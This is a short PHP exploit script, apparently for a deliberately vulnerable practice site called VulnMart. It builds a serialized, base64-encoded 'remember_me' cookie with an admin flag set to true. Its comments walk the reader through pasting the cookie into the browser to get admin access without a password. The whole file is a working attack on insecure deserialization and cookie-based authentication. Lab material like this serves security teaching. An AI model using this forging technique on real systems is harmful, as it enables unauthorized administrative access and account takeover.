<?php
// Run this with: php forge-cookie.php
// Copy the printed value into your browser's remember_me cookie
// (F12 → Application → Cookies → remember_me) on the VulnMart site,
// then refresh any page. You'll be logged in as admin without a password.

class RememberToken {
    public $id;
    public $username;
    public $is_admin;
}

$token = new RememberToken();
$token->id = 1;
$token->username = 'forged-admin';
$token->is_admin = true; // <- the whole point of the exploit

echo base64_encode(serialize($token)) . "\n";
